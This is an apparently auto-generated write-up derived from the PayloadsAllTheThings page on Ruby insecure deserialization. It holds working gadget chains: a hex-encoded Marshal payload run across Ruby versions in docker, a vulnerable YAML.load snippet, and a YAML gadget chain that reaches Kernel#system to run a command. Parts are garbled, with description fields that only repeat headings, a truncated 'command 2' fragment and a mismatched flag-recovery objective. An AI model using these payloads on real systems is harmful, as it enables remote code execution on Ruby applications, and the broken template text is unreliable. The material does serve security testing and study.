# Ruby Deserialization

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-55ED59735B113B2C`
> Repository: swisskyrepo/PayloadsAllTheThings
> Original path: Insecure Deserialization/Ruby.md
> Source: https://github.com/swisskyrepo/PayloadsAllTheThings/blob/08ea40e77db3f42ef8f20c65196f3936a19b6c86/Insecure%20Deserialization/Ruby.md
> License: MIT
> Validation: unverified
> Verification: imported
> Category: miscellaneous

**Category:** `miscellaneous`
**Subcategory:** `general`
**Platform:** Unknown
**Difficulty:** 

## Description

Marshal Deserialization YAML Deserialization References

## Concept

Marshal Deserialization YAML Deserialization References

## Objective

Reproduce the documented solution for Ruby Deserialization and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Marshal Deserialization
- YAML Deserialization
- YAML Deserialization (command 2)
- YAML Deserialization (command 3)

## Tools

file, docker

## Phases

### analysis: Marshal Deserialization

Script to generate and verify the deserialization gadget chain against Ruby 2.0 through to 2.5

```ruby
for i in {0..5}; do docker run -it ruby:2.${i} ruby -e 'Marshal.load(["0408553a1547656d3a3a526571756972656d656e745b066f3a1847656d3a3a446570656e64656e63794c697374073a0b4073706563735b076f3a1e47656d3a3a536f757263653a3a537065636966696346696c65063a0a40737065636f3a1b47656d3a3a5374756253706563696669636174696f6e083a11406c6f616465645f66726f6d49220d7c696420313e2632063a0645543a0a4064617461303b09306f3b08003a1140646576656c6f706d656e7446"].pack("H*")) rescue nil'; done
```

### analysis: YAML Deserialization

Vulnerable code Universal gadget for ruby <= 2.7.2: Universal gadget for ruby 2.x - 3.x.

```ruby
require "yaml"
YAML.load(File.read("p.yml"))
```

### analysis: YAML Deserialization (command 2)

Vulnerable code Universal gadget for ruby &2"
  - !ruby/object:Gem::Source::SpecificFile
      spec:

### analysis: YAML Deserialization (command 3)

Vulnerable code Universal gadget for ruby <= 2.7.2: Universal gadget for ruby 2.x - 3.x.

Documented artifact:
---
- !ruby/object:Gem::Installer
    i: x
- !ruby/object:Gem::SpecFetcher
    i: y
- !ruby/object:Gem::Requirement
  requirements:
    !ruby/object:Gem::Package::TarReader
    io: &1 !ruby/object:Net::BufferedIO
      io: &1 !ruby/object:Gem::Package::TarReader::Entry
         read: 0
         header: "abc"
      debug_output: &1 !ruby/object:Net::WriteAdapter
         socket: &1 !ruby/object:Gem::RequestSet
             sets: !ruby/object:Net::WriteAdapter
                 socket: !ruby/module 'Kernel'
                 method_id: :system
             git_set: id
         method_id: :resolve

## Source

- Repository: `swisskyrepo/PayloadsAllTheThings`
- Path: `Insecure Deserialization/Ruby.md`
- Commit: `08ea40e77db3f42ef8f20c65196f3936a19b6c86`
- URL: https://github.com/swisskyrepo/PayloadsAllTheThings/blob/08ea40e77db3f42ef8f20c65196f3936a19b6c86/Insecure%20Deserialization/Ruby.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
